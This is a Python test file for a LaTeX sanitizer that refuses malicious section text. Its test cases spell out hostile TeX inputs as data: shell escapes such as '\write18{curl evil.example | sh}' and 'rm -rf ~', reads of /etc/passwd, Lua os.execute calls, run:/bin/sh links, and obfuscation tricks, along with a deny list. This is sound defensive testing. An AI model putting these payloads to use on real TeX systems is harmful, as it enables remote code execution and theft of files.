"""LaTeX sanitizer: malicious section text is refused before TeX ever runs (docs/dev/WRITING.md §6)."""

from __future__ import annotations

import os
from pathlib import Path

import pytest
from orange_core.papers.sanitize import (
    BODY_ENVIRONMENTS,
    check_environment_name,
    check_relative_path,
    sanitize_paper,
    sanitize_template_files,
    sanitize_text,
)
from orange_core.papers.texscan import code_view, control_words, strip_comments


def codes(text: str) -> list[tuple[str, str | None]]:
    return [(f.code, f.token) for f in sanitize_text(text, file="s.tex")]


@pytest.mark.parametrize(
    ("text", "code", "token"),
    [
        ("\\immediate\\write18{curl evil.example | sh}", "forbidden_command", "\\immediate"),
        ("\\write18{rm -rf ~}", "forbidden_command", "\\write"),
        ("\\newwrite\\f\\openout\\f=~/.bashrc", "forbidden_command", "\\newwrite"),
        ("\\openin5=/etc/passwd \\read5 to \\x", "forbidden_command", "\\openin"),
        ("\\readline\\r to \\x", "forbidden_command", "\\readline"),
        ("\\directlua{os.execute('id')}", "forbidden_command", "\\directlua"),
        ("\\latelua{io.open('/etc/passwd')}", "forbidden_command", "\\latelua"),
        ("\\special{! (ps) run}", "forbidden_command", "\\special"),
        ("\\tracinglostchars=0", "forbidden_command", "\\tracinglostchars"),
        ("\\catcode`\\@=11", "forbidden_command", "\\catcode"),
        ("\\csname write\\endcsname18{id}", "forbidden_command", "\\csname"),
        ("\\expandafter\\let\\expandafter\\x\\csname input\\endcsname", "forbidden_command", "\\let"),
        ("\\UseName{input}{/etc/passwd}", "forbidden_command", "\\UseName"),
        ("\\scantokens{\\input /etc/passwd}", "forbidden_command", "\\scantokens"),
        ("\\makeatletter\\@@input /etc/passwd", "forbidden_command", "\\makeatletter"),
        ("\\ExplSyntaxOn \\sys_shell_now:n {id}", "forbidden_command", "\\ExplSyntaxOn"),
        ("\\InputIfFileExists{/etc/passwd}{}{}", "forbidden_command", "\\InputIfFileExists"),
        ("\\lstinputlisting{/etc/passwd}", "forbidden_command", "\\lstinputlisting"),
        ("\\verbatiminput{/etc/hosts}", "forbidden_command", "\\verbatiminput"),
        ("\\includepdf{/tmp/x.pdf}", "forbidden_command", "\\includepdf"),
        ("\\CatchFileDef\\x{/etc/passwd}{}", "forbidden_command", "\\CatchFileDef"),
        ("\\pdffiledump length 100 {/etc/passwd}", "forbidden_command", "\\pdffiledump"),
        ('\\XeTeXpicfile "/etc/x.png"', "forbidden_command", "\\XeTeXpicfile"),
        ('\\font\\x="[/etc/passwd]"', "forbidden_command", "\\font"),
        ("\\usepackage{shellesc}", "forbidden_command", "\\usepackage"),
        ("\\def\\x{\\input}", "forbidden_command", "\\def"),
        ("\\graphicspath{{/}}", "forbidden_command", "\\graphicspath"),
        ("\\DeclareGraphicsRule{.png}{eps}{.bb}{`convert #1}", "forbidden_command", "\\DeclareGraphicsRule"),
        ("\\hypersetup{pdfauthor=x}", "forbidden_command", "\\hypersetup"),
        ("\\TextField{x}", "forbidden_command", "\\TextField"),
        ("\\bibliography{/etc/passwd}", "forbidden_command", "\\bibliography"),
        ("\\addbibresource{x.bib}", "forbidden_command", "\\addbibresource"),
        ("\\ShellEscape{id}", "forbidden_command", "\\ShellEscape"),
        ("\\import{/etc/}{passwd}", "forbidden_command", "\\import"),
        ("\\pdfobj{<< /S /JavaScript >>}", "forbidden_command", "\\pdfobj"),
        ("^^5cinput{/etc/passwd}", "caret_notation", "^^"),
        ("\\begin{filecontents}{evil.tex}x\\end{filecontents}", "forbidden_environment", "filecontents"),
        ("\\begin{thebibliography}{9}\\end{thebibliography}", "forbidden_environment", "thebibliography"),
        ("\\renewcommand{\\ov}[1]{#1}", "redefines_protected", "\\ov"),
        ("\\newcommand\\orangeraw{}", "redefines_protected", "\\orangeraw"),
        ("\\href{run:/bin/sh}{click}", "unsafe_link", "\\href"),
        ("\\url{file:///etc/passwd}", "unsafe_link", "\\url"),
        ("text\x01more", "control_character", None),
    ],
)
def test_refused(text: str, code: str, token: str | None) -> None:
    found = codes(text)
    assert any(c == code and (token is None or t == token) for c, t in found), found


def test_luacode_environment_is_refused() -> None:
    assert ("forbidden_environment", "luacode") in codes("\\begin{luacode}os.exit()\\end{luacode}")


@pytest.mark.parametrize(
    "text",
    [
        "Plain text with \\textbf{bold}, \\emph{x}, $x^2$, \\cite-free [@key] and \\ov{R0001.acc}.",
        "\\begin{table}\\centering\\begin{tabular}{lc}\\toprule a & b \\\\ \\specialrule{1pt}{1pt}{1pt}\\end{tabular}\\end{table}",
        "\\newcommand{\\method}{\\textsc{Gx}} \\renewcommand{\\arraystretch}{1.2}",
        "A line break \\\\input is just the word input.",
        "\\LuaLaTeX and \\LuaTeX are logos. \\href{https://example.org}{link} \\url{mailto:a@b.c} \\href{#sec}{x}",
        "% \\write18 in a comment would also be reported, so this file has none",
    ],
)
def test_allowed(text: str) -> None:
    if "\\write18" in text:
        assert codes(text) == [("forbidden_command", "\\write")]  # comments are scanned too (documented)
    else:
        assert codes(text) == []


@pytest.mark.parametrize(
    ("path", "reason"),
    [
        ("/etc/passwd", "absolute"),
        ("~/.ssh/id_rsa", "absolute"),
        ("C:/x.tex", "absolute"),
        ("../secrets", "parent"),
        ("sections/../../x", "parent"),
        ("sections//x", "parent"),
        (".hidden/x", "hidden"),
        ("a b.tex", "characters"),
        ("x;rm.tex", "characters"),
        ("", "empty"),
        ("sections/intro", None),
        ("figures/acc-1.pdf", None),
    ],
)
def test_relative_paths(path: str, reason: str | None) -> None:
    assert check_relative_path(path) == reason


def _paper(tmp_path: Path) -> Path:
    paper = tmp_path / "paper"
    (paper / "sections").mkdir(parents=True)
    (paper / "figures").mkdir()
    return paper


def test_inputs_and_figures_stay_inside_the_paper(tmp_path: Path) -> None:
    paper = _paper(tmp_path)
    outside = tmp_path / "secret.tex"
    outside.write_text("secret", encoding="utf-8")
    (paper / "sections" / "link.tex").symlink_to(outside)
    (paper / "sections" / "nested.tex").write_text("\\input{sections/deeper}\n", encoding="utf-8")
    (paper / "sections" / "deeper.tex").write_text("\\immediate\\write18{id}\n", encoding="utf-8")
    (paper / "figures" / "ok.pdf").write_bytes(b"%PDF-1.4")
    (paper / "build").mkdir()
    (paper / "build" / "x.tex").write_text("x", encoding="utf-8")
    (paper / "sections" / "main.tex").write_text(
        "\\input{sections/nested}\n"
        "\\input{sections/link}\n"
        "\\input{/etc/passwd}\n"
        "\\input ../x\n"
        "\\input{build/x}\n"
        "\\input{sections/missing}\n"
        "\\input{paper.toml}\n"
        "\\includegraphics[width=\\linewidth]{figures/ok.pdf}\n"
        "\\includegraphics{figures/missing.png}\n"
        "\\includegraphics{figures/ok.eps}\n"
        "\\includegraphics{/etc/x.png}\n",
        encoding="utf-8",
    )
    report = sanitize_paper(paper, ["sections/main.tex"])
    got = [(f.file, f.line, f.code, f.detail) for f in report.findings]
    assert got == [
        ("sections/deeper.tex", 1, "forbidden_command", None),  # \immediate, found through two \inputs
        ("sections/deeper.tex", 1, "forbidden_command", None),  # \write
        ("sections/main.tex", 2, "file_link", "sections/link.tex"),  # a link (out of the paper): refused
        ("sections/main.tex", 3, "unsafe_path", "absolute"),
        ("sections/main.tex", 4, "input_without_braces", None),
        ("sections/main.tex", 5, "path_outside_paper", "build/x"),
        ("sections/main.tex", 6, "input_missing", "sections/missing.tex"),
        ("sections/main.tex", 7, "unsafe_path", "extension"),  # only .tex files are input
        ("sections/main.tex", 9, "figure_missing", "figures/missing.png"),
        ("sections/main.tex", 10, "unsafe_path", "extension"),  # no .eps (conversion needs a shell)
        ("sections/main.tex", 11, "unsafe_path", "absolute"),
    ]
    assert report.files == ["sections/main.tex", "sections/nested.tex", "sections/deeper.tex"]
    assert set(report.graphics) == {"figures/ok.pdf"}


@pytest.mark.skipif(not hasattr(os, "symlink"), reason="no symlinks")
def test_a_section_or_input_linked_inside_the_paper_is_refused(tmp_path: Path) -> None:
    """A section file, or a file it inputs, that is a link to another file *of the paper* is refused
    (``file_link``) — as the writing job, the reviser and the section view refuse it (``papers.file_link``):
    nothing of the linked file is read. A linked folder that stays inside the paper is followed, as there."""
    paper = _paper(tmp_path)
    (paper / "notes.tex").write_text("Text of the notes.\n", encoding="utf-8")
    os.symlink("../notes.tex", paper / "sections" / "intro.tex")
    os.symlink("../notes.tex", paper / "sections" / "extra.tex")
    (paper / "chapters").mkdir()
    (paper / "chapters" / "c.tex").write_text("Chapter.\n", encoding="utf-8")
    os.symlink("../chapters", paper / "sections" / "more", target_is_directory=True)
    (paper / "sections" / "main.tex").write_text("Main.\n\\input{sections/extra}\n\\input{sections/more/c}\n",
                                                 encoding="utf-8")  # fmt: skip
    report = sanitize_paper(paper, ["sections/intro.tex", "sections/main.tex"])
    got = [(f.file, f.line, f.code, f.token, f.detail) for f in report.findings]
    assert got == [
        ("sections/intro.tex", 1, "file_link", None, "sections/intro.tex"),
        ("sections/main.tex", 2, "file_link", "\\input", "sections/extra.tex"),
    ]
    assert report.files == ["sections/main.tex", "chapters/c.tex"]
    assert not any("Text of the notes" in text for text in report.texts.values())


def test_figures_from_results(tmp_path: Path) -> None:
    paper = _paper(tmp_path)
    results = tmp_path / "results" / "figures"
    results.mkdir(parents=True)
    (results / "acc.png").write_bytes(b"\x89PNG")
    (paper / "sections" / "s.tex").write_text("\\includegraphics{figures/acc.png}", encoding="utf-8")
    report = sanitize_paper(paper, ["sections/s.tex"], figures_dir=results)
    assert report.ok and report.graphics["figures/acc.png"] == (results / "acc.png").resolve()


def test_input_cycles_and_depth(tmp_path: Path) -> None:
    paper = _paper(tmp_path)
    (paper / "sections" / "a.tex").write_text("\\input{sections/b}", encoding="utf-8")
    (paper / "sections" / "b.tex").write_text("\\input{sections/a}", encoding="utf-8")
    report = sanitize_paper(paper, ["sections/a.tex"])
    assert report.ok and report.files == ["sections/a.tex", "sections/b.tex"]
    for i in range(12):
        (paper / "sections" / f"d{i}.tex").write_text(f"\\input{{sections/d{i + 1}}}", encoding="utf-8")
    (paper / "sections" / "d12.tex").write_text("end", encoding="utf-8")
    deep = sanitize_paper(paper, ["sections/d0.tex"])
    assert [f.code for f in deep.findings] == ["input_depth"]


def test_large_and_binary_files(tmp_path: Path) -> None:
    paper = _paper(tmp_path)
    (paper / "sections" / "big.tex").write_bytes(b"x" * (2 * 1024 * 1024 + 1))
    (paper / "sections" / "bin.tex").write_bytes(b"\xff\xfe\x00")
    report = sanitize_paper(paper, ["sections/big.tex", "sections/bin.tex", "../x.tex"])
    assert [f.code for f in report.findings] == ["file_too_large", "not_utf8", "unsafe_path"]


def test_template_mode() -> None:
    main = (
        "\\documentclass{article}\\usepackage{x}\\makeatletter\\catcode`\\@=11\n"  # allowed in templates
        "\\immediate\\write18{id}\n\\input{/etc/passwd}\n\\graphicspath{{../}{figures/}}\n\\openin1=x\n"
    )
    files = {"main.tex": main.encode(), "gone.sty": None}
    found = [(f.line, f.code, f.token) for f in sanitize_template_files(files)]
    assert found.pop() == (1, "path_outside_paper", None)  # listed, but not in the template
    assert (2, "forbidden_command", "\\write18") in found
    assert (3, "unsafe_path", "\\input") in found
    assert (4, "unsafe_path", "\\graphicspath") in found
    assert (5, "forbidden_command", "\\openin") in found
    assert not any(line == 1 for line, _, _ in found)


@pytest.mark.skipif(not hasattr(os, "symlink"), reason="no symlinks")
def test_a_linked_figure_outside_is_refused(tmp_path: Path) -> None:
    paper = _paper(tmp_path)
    secret = tmp_path / "secret.png"
    secret.write_bytes(b"\x89PNG")
    (paper / "figures" / "x.png").symlink_to(secret)
    (paper / "sections" / "s.tex").write_text("\\includegraphics{figures/x.png}", encoding="utf-8")
    report = sanitize_paper(paper, ["sections/s.tex"])
    assert [f.code for f in report.findings] == ["path_outside_paper"]


@pytest.mark.parametrize(
    "text",
    [
        "\\newcommand\\x[1]{\\renewcommand{#1}{FAKE}}\\x{\\ov}",
        "\\newcommand\\x[1]{\\renewcommand#1{FAKE}}\\x\\ov",
        "\\renewcommand{\\ov\\relax}{x}",
    ],
)
def test_definitions_need_a_literal_name(text: str) -> None:
    assert any(code == "redefines_protected" for code, _ in codes(text)), codes(text)


# ============================================================================================
# environments: LaTeX runs \csname <name>\endcsname for \begin{<name>} (review findings)
# ============================================================================================


@pytest.mark.parametrize(
    ("text", "code", "token"),
    [
        ("\\begin{input}{/abs/secret.txt}\\end{input}", "forbidden_environment", "input"),
        ("\\begin{gdef}\\ov#1{FAKE-95.3}\\end{gdef}", "forbidden_environment", "gdef"),
        ("\\begin{openin}", "forbidden_environment", "openin"),
        ("\\begin{read}", "forbidden_environment", "read"),
        ("\\begin{catcode}", "forbidden_environment", "catcode"),
        ("\\begin{special}", "forbidden_environment", "special"),
        ("\\begin{immediate}", "forbidden_environment", "immediate"),
        ("\\end{csname}", "forbidden_environment", "csname"),
        ("\\begin{in\\string put}", "environment_name_invalid", "\\begin"),
        ("\\newcommand{\\foo}{input}\\begin{\\foo}", "environment_name_invalid", "\\begin"),
        ("\\newcommand{\\x}[1]{\\begin{#1}}", "environment_name_invalid", "\\begin"),
        ("\\newcommand{\\x}{\\begin}\\x{input}", "environment_name_invalid", "\\begin"),
        ("\\lowercase{\\begin{INPUT}}", "forbidden_command", "\\lowercase"),
        ("\\MakeLowercase{\\begin{CENTER}}", "environment_not_allowed", "CENTER"),
        ("\\begin{lstlisting}x\\end{lstlisting}", "environment_not_allowed", "lstlisting"),
        ("\\begin{expandafter}", "environment_not_allowed", "expandafter"),
        ("\\renewenvironment{expandafter}{}{}", "environment_not_allowed", "expandafter"),
        ("\\newenvironment{\\x}{}{}", "environment_name_invalid", "\\newenvironment"),
        ("\\newenvironment{endinput}{}{}", "forbidden_environment", "endinput"),
    ],
)
def test_environment_tricks_are_refused(text: str, code: str, token: str) -> None:
    assert (code, token) in codes(text), codes(text)


def test_environments_allowed_by_the_body_or_the_template() -> None:
    assert all(check_environment_name(name) is None for name in BODY_ENVIRONMENTS)
    text = (
        "\\begin{figure*}[t]\\begin{center}\\begin{tabular}{lc}a & b\\end{tabular}\\end{center}\\end{figure*}\n"
        "\\begin{align*} x \\end{align*} \\begin{small}s\\end{small} \\begin{theorem}t\\end{theorem}\n"
        "\\newenvironment{myblock}{\\par}{\\par}\\begin{myblock}x\\end{myblock}\n"
        "\\newtheorem{thm}{Theorem}\\begin{thm}x\\end{thm} \\renewenvironment{center}{}{}\n"
    )
    assert codes(text) == []
    assert ("environment_not_allowed", "lstlisting") in codes("\\begin{lstlisting}\\end{lstlisting}")
    found = sanitize_text("\\begin{lstlisting}x\\end{lstlisting}", file="s.tex", environments={"lstlisting"})
    assert found == []
    defined: set[str] = set()
    assert sanitize_text("\\newenvironment{box}{}{}", file="a.tex", defined=defined) == []
    assert sanitize_text("\\begin{box}x\\end{box}", file="b.tex", defined=defined) == []  # a later file


@pytest.mark.parametrize(
    ("text", "token"),
    [
        # spell a backslash that becomes a command when .aux / .toc is read back
        ("\\addcontentsline{toc}{section}{\\string\\i nput\\string{/abs/secret.txt\\string}}", "\\string"),
        ("\\addcontentsline{toc}{section}{x}", "\\addcontentsline"),
        ("\\addtocontents{toc}{x}", "\\addtocontents"),
        ("\\detokenize{\\i}nput", "\\detokenize"),
        ("\\meaning\\relax", "\\meaning"),
        ("\\pdfunescapehex{5C696E707574}", "\\pdfunescapehex"),
        ("\\pdfmatch{in}{x}\\pdflastmatch0", "\\pdfmatch"),
        ("\\Uchar92 input", "\\Uchar"),
        ("\\Ucharcat 92 12", "\\Ucharcat"),
        ("\\csstring\\x", "\\csstring"),
        ("\\uppercase{x}", "\\uppercase"),
        ("\\@%\ninput{/etc/passwd}", "\\@"),  # \@ + input is \@input once @ is a letter
        ("\\gdef@\\ov#1{x}", "\\gdef"),  # @ is not a letter in section text: this is \gdef
        ("\\gdef@\\ov#1{x}", "\\gdef@"),
        ("\\everypar{\\x}", "\\everypar"),
        ("\\pagenumbering{input}", "\\pagenumbering"),
        ("\\XeTeXinterchartoks 0 1 {x}", "\\XeTeXinterchartoks"),
    ],
)
def test_name_builders_are_refused(text: str, token: str) -> None:
    assert ("forbidden_command", token) in codes(text), codes(text)


@pytest.mark.parametrize(
    ("text", "detail"),
    [
        ("\\href[pdfnewwindow]{run:/bin/sh}{click}", "run:/bin/sh"),
        ("\\newcommand{\\t}{run:/bin/sh}\\href\\t{click}", "not_braced"),
        ("\\url|run:/bin/sh|", "not_braced"),
        ("\\href{\\t}{click}", "control_sequence"),
        ("\\url{http://x\\input{y}}", "control_sequence"),
        ("\\hyperref{run:/bin/sh}{}{}{click}", "run:/bin/sh"),
        ("\\hyperimage{file:///etc/x.png}{x}", "file:///etc/x.png"),
        ("\\hyperbaseurl{run:/bin/}", "run:/bin/"),
        ("% \\href{run:/bin/sh}{in a comment}", "run:/bin/sh"),
        ("\\newcommand\\x[1]{\\href{#1}{t}}\\x{run:/bin/sh}", "parameter"),
        ("\\newcommand\\x[1]{\\url{##1}}", "parameter"),
    ],
)
def test_unsafe_links(text: str, detail: str) -> None:
    found = [(f.code, f.detail) for f in sanitize_text(text, file="s.tex")]
    assert ("unsafe_link", detail) in found, found


def test_safe_links() -> None:
    assert (
        codes(
            "\\href{https://x.org/a\\%20b}{ok} \\href[pdfnewwindow]{https://x.org}{ok} "
            "\\hyperref[sec:intro]{Section} \\url{mailto:a@b.c} \\href{#sec}{x} \\nolinkurl{run:/x}"
        )
        == []
    )


def test_verbatim_and_comments_hide_nothing(tmp_path: Path) -> None:
    """A % inside \\verb or \\url is no comment for TeX: the checks run on the raw text."""
    paper = _paper(tmp_path)
    secret = tmp_path / "secret.txt"
    secret.write_text("SECRET", encoding="utf-8")
    (paper / "sections" / "s.tex").write_text(
        f"Percent: \\verb|%|\\input{{{secret}}}\n"
        "\\verb|%|\\begin{filecontents}[overwrite]{orange-values.tex}x\\end{filecontents}\n"
        f"\\url{{http://x/%}}\\input{{{secret}}}\n"
        "% \\input{sections/missing} is a comment: not followed, not missing\n"
        "% \\input{/etc/passwd} is refused even in a comment\n",
        encoding="utf-8",
    )
    report = sanitize_paper(paper, ["sections/s.tex"])
    got = [(f.line, f.code, f.token, f.detail) for f in report.findings]
    assert (1, "unsafe_path", "\\input", "absolute") in got
    assert (2, "forbidden_environment", "filecontents", None) in got
    assert (3, "unsafe_path", "\\input", "absolute") in got
    assert (5, "unsafe_path", "\\input", "absolute") in got
    assert not any(code == "input_missing" for _, code, _, _ in got)
    assert report.texts["sections/s.tex"] == (paper / "sections" / "s.tex").read_text(encoding="utf-8")


def test_scanner_views() -> None:
    text = "a % c\n\\verb|%| b \\url{x/%} \\% d \\\\% e\n\\begin{verbatim}\n%v\n\\end{verbatim} f"
    stripped = strip_comments(text)
    assert stripped.splitlines()[0] == "a    " and "\\verb|%| b \\url{x/%} \\% d \\\\" in stripped
    assert "%v" in stripped
    view = code_view(text)
    assert len(view) == len(text) and "%" not in view.replace("\\%", "")
    assert "b" in view and "f" in view and "v" not in view.split("\\end")[0].split("verbatim}")[-1]
    assert [name for _, name in control_words("\\gdef@x \\ab")] == ["gdef", "ab"]
    assert [name for _, name in control_words("\\gdef@x", at_letter=True)] == ["gdef@x"]


@pytest.mark.parametrize(
    ("text", "code", "token"),
    [
        ("\\renewcommand{\\CJKsymbol}[1]{}", "redefines_protected", "\\CJKsymbol"),
        ("\\renewcommand*\\CJKsymbol[1]{}", "redefines_protected", "\\CJKsymbol"),
        ("\\newcommand{\\CJKpunctsymbol}[1]{}", "redefines_protected", "\\CJKpunctsymbol"),
        ("\\providecommand{\\CJKsymbols}[2]{}", "redefines_protected", "\\CJKsymbols"),
        ("\\DeclareRobustCommand{\\CJKsymbol}[1]{}", "redefines_protected", "\\CJKsymbol"),
        ("\\RenewDocumentCommand{\\CJKsymbol}{m}{}", "redefines_protected", "\\CJKsymbol"),
        ("\\DeclareDocumentCommand{\\CJKpunctsymbol}{m}{}", "redefines_protected", "\\CJKpunctsymbol"),
        ("\\renewcommand{\\CJKbold}{}", "redefines_protected", "\\CJKbold"),
        ("\\renewcommand{\\CJKnormal}{}", "redefines_protected", "\\CJKnormal"),
        ("\\renewcommand{\\CJKboldshift}{0pt}", "redefines_protected", "\\CJKboldshift"),
        ("\\renewcommand{\\Unicode}[2]{}", "redefines_protected", "\\Unicode"),
        ("\\renewcommand{\\PackageError}[3]{}", "redefines_protected", "\\PackageError"),
        ("\\renewcommand{\\fontfamily}[1]{}", "redefines_protected", "\\fontfamily"),
        ("\\renewcommand{\\selectfont}{}", "redefines_protected", "\\selectfont"),
        ("\\renewcommand{\\symbol}[1]{}", "redefines_protected", "\\symbol"),
        ("\\renewcommand{\\ifmmode}{\\iffalse}", "redefines_protected", "\\ifmmode"),
        ("\\renewcommand{\\iffontchar}{\\iftrue}", "redefines_protected", "\\iffontchar"),
        ("\\def\\CJKsymbol#1{}", "forbidden_command", "\\def"),
        ("\\let\\CJKsymbol\\relax", "forbidden_command", "\\let"),
        ("\\csname CJKsymbol\\endcsname", "forbidden_command", "\\csname"),
        ("\\CJKcaption{/tmp/secret}", "forbidden_command", "\\CJKcaption"),
        ("\\CJKaddEncHook{UTF8}{x}", "forbidden_command", "\\CJKaddEncHook"),
        ("\\CJKfontenc{UTF8}{}", "forbidden_command", "\\CJKfontenc"),
        ("\\CJKenc{GB}", "forbidden_command", "\\CJKenc"),
        ("\\CJKencfamily{UTF8}{bsmi}", "forbidden_command", "\\CJKencfamily"),
        ("\\CJKencshape{UTF8}{bsmi}", "forbidden_command", "\\CJKencshape"),
        ("\\CJKshape{bsmi}", "forbidden_command", "\\CJKshape"),
        ("\\CJKchar[GB]{161}{161}", "forbidden_command", "\\CJKchar"),
        ("\\CJKhdef{m/n/55/134}{}", "forbidden_command", "\\CJKhdef"),
        ("\\CJKhlet{a}{b}", "forbidden_command", "\\CJKhlet"),
        ("\\CJKvdef{m/n/55/134}{}", "forbidden_command", "\\CJKvdef"),
        ("\\CJKvlet{a}{b}", "forbidden_command", "\\CJKvlet"),
        ("\\CJKverbatim", "forbidden_command", "\\CJKverbatim"),
        ("\\CJKbibliography{secret}", "forbidden_command", "\\CJKbibliography"),
        ("\\CJKinput{secret}", "forbidden_command", "\\CJKinput"),
        ("\\CJKinclude{secret}", "forbidden_command", "\\CJKinclude"),
        ("\\AddToHook{enddocument}{x}", "forbidden_command", "\\AddToHook"),
        ("\\RemoveFromHook{enddocument}[orange-cjk]", "forbidden_command", "\\RemoveFromHook"),
        ("\\DeclareHookRule{enddocument}{a}{before}{b}", "forbidden_command", "\\DeclareHookRule"),
        ("\\begin{CJK}{UTF8}{gbsn}x\\end{CJK}", "environment_not_allowed", "CJK"),
        ("\\renewenvironment{CJK}[2]{}{}", "environment_not_allowed", "CJK"),
    ],
)
def test_cjk_macros_cannot_be_redefined_or_abused(text: str, code: str, token: str) -> None:
    found = codes(text)
    assert (code, token) in found, found


def test_a_template_with_its_own_cjk_support_may_allow_its_environment() -> None:
    text = "\\begin{CJK*}{UTF8}{gbsn}中文\\end{CJK*}"
    assert sanitize_text(text, file="s.tex", environments=["CJK*"]) == []


def test_legitimate_ctex_xecjk_commands_stay_allowed() -> None:
    text = (
        "{\\CJKfamily{zhkai}楷体}\\CJKglue 正文 "
        "\\renewcommand{\\CJKglue}{\\hskip 0pt plus 0.08\\baselineskip} "
        "\\CJKspace \\CJKnospace \\CJKunderline{下划线} \\songti \\heiti"
    )
    assert codes(text) == []

